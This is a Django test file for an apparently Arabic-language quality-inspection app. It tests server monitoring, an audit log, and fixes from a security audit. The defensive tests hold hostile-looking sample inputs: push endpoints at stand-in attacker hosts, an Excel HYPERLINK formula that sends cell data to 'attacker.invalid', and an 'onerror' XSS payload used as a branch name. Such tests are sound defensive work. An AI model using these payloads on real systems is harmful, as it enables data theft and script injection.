"""The server's resources, the system log and audit fixes."""
import datetime
import os

from django.contrib.auth.models import User
from django.urls import reverse
from django.utils import timezone

from .. import push  # noqa: E402
from ..models import (
    Branch,
    Evaluation,
    Profile,
)
from .helpers import LoggedIn, _ua_keys, make_item, setUpModule, tearDownModule  # noqa: F401  (run before / after this file's tests)


class ServerMonitorTests(LoggedIn):
    """«موارد الجهاز»: system admins only by default, readings stored lightly, warnings on the dashboard."""

    def setUp(self):
        from ..permissions import forget_roles
        forget_roles()

    def user(self, name, role, caps=None):
        u = User.objects.create_user(name, password="x", first_name=name)
        Profile.objects.create(user=u, role=role, caps=caps)
        return u

    def test_only_system_admin_by_default(self):
        r = self.client.get(reverse("server"))
        self.assertEqual(r.status_code, 200)
        self.assertContains(r, "موارد الجهاز")
        self.assertContains(self.client.get(reverse("settings")), reverse("server"))
        for role in ("quality_manager", "inspector", "branch_manager", "viewer"):
            self.client.force_login(self.user(role, role))
            self.assertEqual(self.client.get(reverse("server")).status_code, 403, role)

    def test_permission_can_be_ticked(self):
        self.client.force_login(self.user("qm", "quality_manager", caps=["server.view"]))
        self.assertEqual(self.client.get(reverse("server")).status_code, 200)
        self.assertContains(self.client.get(reverse("settings")), reverse("server"))

    def test_levels(self):
        from ..monitor import level, worst
        self.assertEqual(level("disk", 50), "good")
        self.assertEqual(level("disk", 85), "mid")
        self.assertEqual(level("disk", 95), "bad")
        self.assertIsNone(level("temp", None))
        self.assertEqual(worst(["good", None, "mid", "good"]), "mid")
        self.assertEqual(worst([]), "good")

    def test_record_keeps_a_short_window(self):
        from unittest import mock

        from .. import monitor
        from ..models import ResourceSample
        now = timezone.now()
        old = ResourceSample.objects.create(at=now - datetime.timedelta(hours=monitor.KEEP_HOURS + 1), cpu=1)
        # the sampler (monitor/recorder.py) measures the sizes
        sizes = mock.patch.object(monitor.recorder, "sizes", return_value={"db_bytes": 5, "media_bytes": 7, "backups_bytes": None})
        with sizes as walked:
            row = monitor.record(now)
            self.assertEqual(walked.call_count, 1)
            if os.path.exists("/proc/meminfo"):   # Linux only: Windows gives no memory reading
                self.assertIsNotNone(row.mem)
            self.assertFalse(ResourceSample.objects.filter(pk=old.pk).exists())
            # too soon: skipped (a second worker, or a restart)
            self.assertIsNone(monitor.record(now + datetime.timedelta(seconds=30)))
            later = monitor.record(now + datetime.timedelta(seconds=monitor.INTERVAL))
            self.assertEqual(walked.call_count, 1)    # sizes only once an hour
        self.assertIsNone(later.db_bytes)
        self.assertEqual(monitor.latest_sizes()["media_bytes"], 7)
        self.assertEqual(ResourceSample.objects.count(), 2)

    def test_disks_and_folder_sizes_are_read_on_any_system(self):
        """Also on Windows, which has no fcntl, statvfs or st_blocks."""
        import pathlib
        import tempfile

        from .. import monitor
        with tempfile.TemporaryDirectory() as folder:
            (pathlib.Path(folder) / "photo.jpg").write_bytes(b"x" * 5000)
            self.assertGreaterEqual(monitor.storage.folder_size(folder), 5000)
            disk = monitor.disk(folder)
            self.assertGreater(disk["total"], 0)
            self.assertTrue(0 <= disk["pct"] <= 100)
            self.assertEqual(disk["key"], monitor.disk(folder)["key"])
        held = monitor.recorder._lock()
        self.assertIsNotNone(held)
        held.close()

    def test_history_chart_breaks_on_gaps(self):
        from .. import monitor
        from ..models import ResourceSample
        now = timezone.now()
        for m in (120, 115, 110, 30, 25):        # a gap of over an hour in the middle
            ResourceSample.objects.create(at=now - datetime.timedelta(minutes=m), cpu=40, mem=50, load1=0.5, disk=60)
        h = monitor.history(6, now)
        cpu = next(c for c in h["charts"] if c["key"] == "cpu")
        self.assertEqual(len(cpu["chart"]["paths"]), 2)
        self.assertEqual(cpu["now"], 40)
        r = self.client.get(reverse("server") + "?h=6")
        self.assertContains(r, "srv-trend")

    def test_backups_show_google_drive_copy(self):
        import os
        import tempfile
        import time
        from unittest import mock

        from .. import monitor
        with tempfile.TemporaryDirectory() as root, mock.patch.dict(os.environ, {"MONITOR_BACKUPS_DIR": root}):
            env = os.path.join(root, "auto", "prod")
            os.makedirs(env)
            open(os.path.join(env, "LAST_OK"), "w").write("2026-12-08T03:30:00+02:00\n")
            self.assertIsNone(monitor.backups()["auto"][0]["drive"])           # Drive copy not set up
            self.assertNotContains(self.client.get(reverse("server")), "جوجل درايف")
            open(os.path.join(env, "DRIVE_OK"), "w").write("x\n")
            self.assertEqual(monitor.backups()["auto"][0]["drive"]["level"], "good")
            self.assertContains(self.client.get(reverse("server")), "آخر رفع من")
            t = time.time() + 5
            with open(os.path.join(env, "DRIVE_FAILED"), "w") as f:
                f.write("2026-12-08\ntoken expired\n")
            os.utime(os.path.join(env, "DRIVE_FAILED"), (t, t))
            d = monitor.backups()["auto"][0]["drive"]
            self.assertEqual((d["level"], d["failed"], d["text"]), ("bad", True, "token expired"))
            self.assertContains(self.client.get(reverse("server")), "الرفع فشل")

    def test_drive_link_expiry_warns_on_dashboard(self):
        import datetime as dt
        import os
        import tempfile
        from unittest import mock

        from .. import monitor
        with tempfile.TemporaryDirectory() as root, mock.patch.dict(os.environ, {"MONITOR_BACKUPS_DIR": root}):
            env = os.path.join(root, "auto", "prod")
            os.makedirs(env)
            open(os.path.join(env, "LAST_OK"), "w").write("x\n")
            open(os.path.join(env, "DRIVE_OK"), "w").write("x\n")
            exp = os.path.join(env, "DRIVE_LINK_EXPIRES")
            open(exp, "w").write((dt.datetime.now(dt.timezone.utc) + dt.timedelta(days=5)).isoformat() + "\n")
            self.assertEqual(monitor.drive_alerts(), [])
            self.assertContains(self.client.get(reverse("server")), "ربط جوجل درايف")
            open(exp, "w").write((dt.datetime.now(dt.timezone.utc) + dt.timedelta(hours=20)).isoformat() + "\n")
            self.assertEqual(monitor.drive_alerts()[0]["level"], "mid")
            self.assertContains(self.client.get(reverse("dashboard")), "هيخلص قريب")
            open(exp, "w").write((dt.datetime.now(dt.timezone.utc) - dt.timedelta(hours=1)).isoformat() + "\n")
            self.assertEqual(monitor.drive_alerts()[0]["level"], "bad")
            self.client.force_login(self.user("qm2", "quality_manager"))
            self.assertNotContains(self.client.get(reverse("dashboard")), "جوجل درايف")

    def test_privacy_page_is_public(self):
        self.client.logout()
        r = self.client.get(reverse("privacy"))
        self.assertEqual(r.status_code, 200)
        self.assertContains(r, "drive.file")
        self.assertContains(self.client.get(reverse("login")), reverse("privacy"))

    def test_dashboard_warns_admins_only_under_pressure(self):
        from ..models import ResourceSample
        ResourceSample.objects.create(at=timezone.now(), cpu=20, mem=50, load1=0.1, disk=60)
        self.assertNotContains(self.client.get(reverse("dashboard")), "srv-alert")
        ResourceSample.objects.create(at=timezone.now() + datetime.timedelta(seconds=1), cpu=20, mem=50, load1=0.1,
                                      disk=93)
        r = self.client.get(reverse("dashboard"))
        self.assertContains(r, "الجهاز عليه ضغط")
        self.assertContains(r, "srv-alert bad")
        self.client.force_login(self.user("qm", "quality_manager"))
        self.assertNotContains(self.client.get(reverse("dashboard")), "srv-alert")


class SystemLogTests(LoggedIn):
    """«سجل النظام»: changes to users, jobs, items, settings and deletions, who made them and when."""

    def setUp(self):
        self.gom = Branch.objects.create(name="البستان")

    def entries(self, **kw):
        from ..models import AuditEntry
        return list(AuditEntry.objects.filter(**kw).order_by("id"))

    def test_new_user_is_one_entry_with_job_and_branches(self):
        self.client.post(reverse("user_new"), {"full_name": "أحمد علي", "username": "Ahmed", "role": "inspector",
                                               "branches": [self.gom.pk], "password": "Qual1ty-Pass!",
                                               "is_active": "on"})
        rows = self.entries(area="users", object_id=str(User.objects.get(username="ahmed").pk))
        self.assertEqual(len(rows), 1, [(r.action, r.object_label, r.changes) for r in rows])
        e = rows[0]
        self.assertEqual((e.action, e.user, e.object_label), ("add", self.admin_user, "أحمد علي"))
        fields = {c["field"]: c for c in e.changes}
        self.assertEqual(fields["الفروع"]["added"], ["البستان"])
        self.assertIn("الوظيفة", fields)
        self.assertNotIn("كلمة السر", fields)

    def test_permissions_change_lists_added_and_removed(self):
        from ..models import Role
        job = Role.objects.get(code="inspector")
        before = set(job.caps)
        job.caps = sorted((before - {"plan.view"}) | {"branches.delete"})
        job.save()
        e = self.entries(area="jobs")[-1]
        self.assertEqual(e.action, "edit")
        row = e.changes[0]
        self.assertEqual(row["added"], ["الفروع: يمسح"])
        self.assertEqual(row["removed"], ["خطة الزيارات: يشوف"])

    def test_item_edit_and_delete(self):
        item = make_item("نظافة الأرضيات")
        item.name = "نظافة الأرض"
        item.save()
        item.save()   # nothing changed: no entry
        e = self.entries(area="items", action="edit")
        self.assertEqual(len(e), 1)
        self.assertEqual(e[0].changes, [{"field": "البند", "old": "نظافة الأرضيات", "new": "نظافة الأرض"}])
        self.gom.delete()
        self.assertEqual(self.entries(area="branches", action="delete")[0].object_label, "البستان")

    def test_trash_moves_are_logged_but_report_saves_are_not(self):
        e = Evaluation.objects.create(branch=self.gom, date=datetime.date(2026, 1, 1))
        e.notes = "x"
        e.save()
        self.assertEqual(self.entries(area="trash"), [])
        self.client.post(reverse("evaluation_delete", args=[e.pk]))
        self.client.post(reverse("evaluation_restore", args=[e.pk]))
        self.assertEqual([x.action for x in self.entries(area="trash")], ["delete", "restore"])

    def test_page_and_permission(self):
        make_item("بند")
        page = self.client.get(reverse("syslog"))
        self.assertContains(page, "بند «بند»")
        self.assertContains(self.client.get(reverse("settings")), reverse("syslog"))
        self.assertEqual(self.client.get(reverse("syslog") + "?area=users").status_code, 200)
        u = User.objects.create_user("q", password="x")
        Profile.objects.create(user=u, role="quality_manager")
        self.client.force_login(u)
        self.assertEqual(self.client.get(reverse("syslog")).status_code, 403)

    def test_long_values_wrap_on_a_phone(self):
        """A long old/new value (a list saved as text) gets its own direction and may wrap, so it can't widen the page."""
        item = make_item("بند")
        item.name = "بند جديد"
        item.save()
        self.assertContains(self.client.get(reverse("syslog")), '<s dir="auto">بند</s> ← <b dir="auto">بند جديد</b>', html=False)
        from pathlib import Path
        css = (Path(__file__).resolve().parents[1] / "static" / "quality" / "pages.css").read_text(encoding="utf-8")
        rule = css.split(".h-chg{", 1)[1].split("}", 1)[0]
        self.assertNotIn("nowrap", rule)
        self.assertIn("overflow-wrap:anywhere", rule)


class AuditFixTests(LoggedIn):
    """A non-admin who manages users or jobs can't reach past their own power, plus the network-facing fixes from
    the security audit (push endpoints, client address, MCP shifts, security settings)."""

    def setUp(self):
        self.gom = Branch.objects.create(name="البستان")
        self.shorouk = Branch.objects.create(name="الشروق")

    def user(self, name, role, caps=None, branches=(), **profile):
        u = User.objects.create_user(name, password="Old-Pass-123", first_name=name)
        p = Profile.objects.create(user=u, role=role, caps=caps, must_change_password=False, **profile)
        p.branches.set(branches)
        return u

    def test_user_manager_cannot_reset_password_of_stronger_account(self):
        actor = self.user("mgr", "branch_manager", ["users.view", "users.edit"], [self.gom])
        qm = self.user("qm", "quality_manager")
        weak = self.user("weak", "viewer", ["users.view"], [self.gom])
        self.client.force_login(actor)
        form = {"full_name": "qm", "username": "qm", "role": "quality_manager", "password": "Zx9!temp-Pass-4471"}
        self.assertContains(self.client.post(reverse("user_edit", args=[qm.pk]), form), "مينفعش تغيّر كلمة سر")
        qm.refresh_from_db()
        self.assertTrue(qm.check_password("Old-Pass-123"))
        self.assertEqual(self.client.post(reverse("user_toggle", args=[qm.pk])).status_code, 403)
        self.assertTrue(User.objects.get(pk=qm.pk).is_active)
        # someone with no more than the manager has can still get a new password
        r = self.client.post(reverse("user_edit", args=[weak.pk]), {
            "full_name": "weak", "username": "weak", "role": "viewer", "branches": [self.gom.pk],
            "caps_sent": "1", "caps": ["users.view"], "password": "Zx9!temp-Pass-4471"})
        self.assertEqual(r.status_code, 302)
        weak.refresh_from_db()
        self.assertTrue(weak.check_password("Zx9!temp-Pass-4471"))

    def test_user_manager_cannot_hand_out_branch_reach_or_mcp(self):
        from ..permissions import allowed_branches, can_mcp
        actor = self.user("mgr", "branch_manager", ["users.view", "users.edit", "report.quality.view"], [self.gom])
        self.client.force_login(actor)
        self.client.post(reverse("user_new"), {
            "full_name": "Alt", "username": "alt", "role": "branch_manager", "caps_sent": "1",
            "caps": ["report.quality.view"], "all_branches": "on", "mcp_access": "on",
            "branches": [self.gom.pk, self.shorouk.pk], "password": "Zx9!temp-Pass-4471", "is_active": "on"})
        alt = User.objects.get(username="alt")
        self.assertFalse(alt.profile.all_branches)
        self.assertFalse(can_mcp(alt))
        self.assertEqual(list(allowed_branches(alt)), [self.gom])

    def test_job_editor_cannot_pull_a_job_under_their_own(self):
        from ..models import Role
        from ..permissions import descendants, forget_roles
        area = Role.objects.create(code="job_area", name="مدير منطقة", caps=["jobs.view", "jobs.edit"])
        sub = Role.objects.create(code="job_sub", name="مساعد", caps=[], parent=area)
        mine = Role.objects.create(code="job_mine", name="مشرف", caps=[], parent=area)
        forget_roles()
        actor = self.user("area", "job_area", branches=[self.gom])
        qm = Role.objects.get(code="quality_manager")
        self.client.force_login(actor)
        r = self.client.post(reverse("job_edit", args=[qm.pk]), {"name": qm.name, "help": qm.help,
                                                                   "parent": area.pk, "home": qm.home})
        self.assertEqual(r.status_code, 200)
        forget_roles()
        self.assertNotIn("quality_manager", descendants("job_area"))
        # rearranging inside their own part of the chart is still fine
        r = self.client.post(reverse("job_edit", args=[mine.pk]), {"name": mine.name, "parent": sub.pk})
        self.assertRedirects(r, reverse("org"))
        self.assertEqual(Role.objects.get(pk=mine.pk).parent, sub)

    def test_mcp_shifts_need_the_team_map_permission(self):
        from unittest import mock

        from .. import api
        mgr = self.user("mgr", "branch_manager", ["report.quality.view"], [self.gom], mcp_access=True)
        sub = self.user("sub", "inspector", branches=[self.gom])
        with mock.patch("quality.tracking.team_users", return_value=[sub]):
            self.assertEqual(api.data_shifts(Branch.objects.all(), user=mgr)["team_size"], 0)
            Profile.objects.filter(user=mgr).update(caps=["report.quality.view", "team_map.view"])
            mgr = User.objects.get(pk=mgr.pk)
            self.assertEqual(api.data_shifts(Branch.objects.all(), user=mgr)["team_size"], 1)

    def test_push_only_to_browser_push_services(self):
        from unittest import mock

        from ..models import PushSubscription
        self.assertTrue(push.push_endpoint_ok("https://fcm.googleapis.com/fcm/send/x"))
        self.assertTrue(push.push_endpoint_ok("https://updates.push.services.mozilla.com/wpush/v2/x"))
        self.assertTrue(push.push_endpoint_ok("https://web.push.apple.com/x"))
        for bad in ("https://attacker.example/x", "http://fcm.googleapis.com/x", "https://fcm.googleapis.com:8443/x",
                    "https://fcm.googleapis.com.evil.example/x", "https://127.0.0.1/x"):
            self.assertFalse(push.push_endpoint_ok(bad), bad)
        _, p256dh, auth = _ua_keys()
        r = self.client.post("/push/subscribe/", {"endpoint": "https://attacker.example/sub",
                                                  "keys": {"p256dh": p256dh, "auth": auth}},
                             content_type="application/json")
        self.assertEqual(r.status_code, 400)
        old = PushSubscription.objects.create(user=self.admin_user, endpoint="https://attacker.example/old",
                                              p256dh=p256dh, auth=auth)
        with mock.patch.object(push, "_post") as post:
            self.assertEqual(push.send_one(old, {"title": "x"}), 0)
        post.assert_not_called()
        self.assertFalse(PushSubscription.objects.filter(pk=old.pk).exists())

    def test_client_address_ignores_what_the_client_puts_in_x_forwarded_for(self):
        from django.test import RequestFactory

        from ..security import client_ip
        rf = RequestFactory()
        cases = [("8.8.8.8, 41.1.1.1", "127.0.0.1", "41.1.1.1"),               # Funnel appends the real client
                 ("8.8.8.8", "192.168.1.5", "192.168.1.5"),                      # LAN client talking to us directly
                 ("8.8.8.8, 41.1.1.1, 172.18.0.1", "172.18.0.5", "41.1.1.1"),    # Funnel -> Docker -> nginx
                 ("", "41.1.1.1", "41.1.1.1")]
        for xff, peer, want in cases:
            with self.settings(TRUSTED_PROXIES=["127.0.0.0/8", "172.18.0.0/16"]):   # as on Docker (config/proxies.py)
                req = rf.get("/", HTTP_X_FORWARDED_FOR=xff, REMOTE_ADDR=peer) if xff else rf.get("/", REMOTE_ADDR=peer)
                self.assertEqual(client_ip(req), want, (xff, peer))

    def test_system_log_viewer_cannot_change_security_settings(self):
        from ..models import BlockedIP, SecuritySettings
        viewer = self.user("auditor", "viewer", ["syslog.view"], [self.gom])
        before = SecuritySettings.objects.get().blocked_networks
        blocked = BlockedIP.objects.create(ip="203.0.113.5", until=timezone.now() + datetime.timedelta(hours=1))
        self.client.force_login(viewer)
        self.assertEqual(self.client.get(reverse("security")).status_code, 200)
        self.assertEqual(self.client.post(reverse("security"), {"blocked_networks": "127.0.0.0/8"}).status_code, 403)
        self.assertEqual(self.client.post(reverse("security"), {"unblock": blocked.pk}).status_code, 403)
        self.assertEqual(SecuritySettings.objects.get().blocked_networks, before)
        self.assertTrue(BlockedIP.objects.filter(pk=blocked.pk).exists())

    def test_excel_stores_user_text_as_text_not_formulas(self):
        from openpyxl import Workbook

        from ..excel import _sheet
        ws = _sheet(Workbook(), "t", ["note"], [['=HYPERLINK("https://attacker.invalid/?d="&A1,"open")']], [10],
                    first=True)
        self.assertEqual(ws["A2"].data_type, "s")
        self.assertTrue(ws["A2"].value.startswith("=HYPERLINK"))

    def test_presence_names_only_reports_the_user_may_open(self):
        hidden = Evaluation.objects.create(branch=self.shorouk, date=datetime.date(2026, 5, 6), kind="quality",
                                           created_by=self.admin_user)
        viewer = self.user("bm", "branch_manager", branches=[self.gom])
        self.client.force_login(viewer)
        self.assertEqual(self.client.post(reverse("presence"), {"page": f"/evaluations/{hidden.pk}/"}).status_code, 204)
        self.assertNotIn("الشروق", Profile.objects.get(user=viewer).activity)
        self.client.post(reverse("presence"), {"page": f"/evaluate/?branch={self.shorouk.pk}"})
        self.assertNotIn("الشروق", Profile.objects.get(user=viewer).activity)

    def test_password_change_drops_other_logins_phone_notifications(self):
        from django.test import Client

        from ..models import PushSubscription
        u = self.user("insp", "inspector", branches=[self.gom])
        _, p256dh, auth = _ua_keys()
        thief, owner = Client(), Client()
        for c, end in ((thief, "thief"), (owner, "owner")):
            c.force_login(u)
            c.post("/push/subscribe/", {"endpoint": f"https://fcm.googleapis.com/fcm/send/{end}",
                                        "keys": {"p256dh": p256dh, "auth": auth}}, content_type="application/json")
        r = owner.post("/password/", {"old_password": "Old-Pass-123", "new_password1": "New-Pass-98765",
                                      "new_password2": "New-Pass-98765"})
        self.assertEqual(r.status_code, 302)
        self.assertEqual(list(PushSubscription.objects.filter(user=u).values_list("endpoint", flat=True)),
                         ["https://fcm.googleapis.com/fcm/send/owner"])

    def test_team_map_shows_branch_names_as_text(self):
        """A branch name is put in the map tooltip as text, so HTML in it is never run."""
        Branch.objects.create(name="<img src=x onerror=alert(1)>", latitude=30.04, longitude=31.23)
        page = self.client.get(reverse("live_map")).content.decode()
        self.assertIn("bindTooltip(el('span', null, b.name)", page)
        self.assertNotIn("bindTooltip(b.name", page)
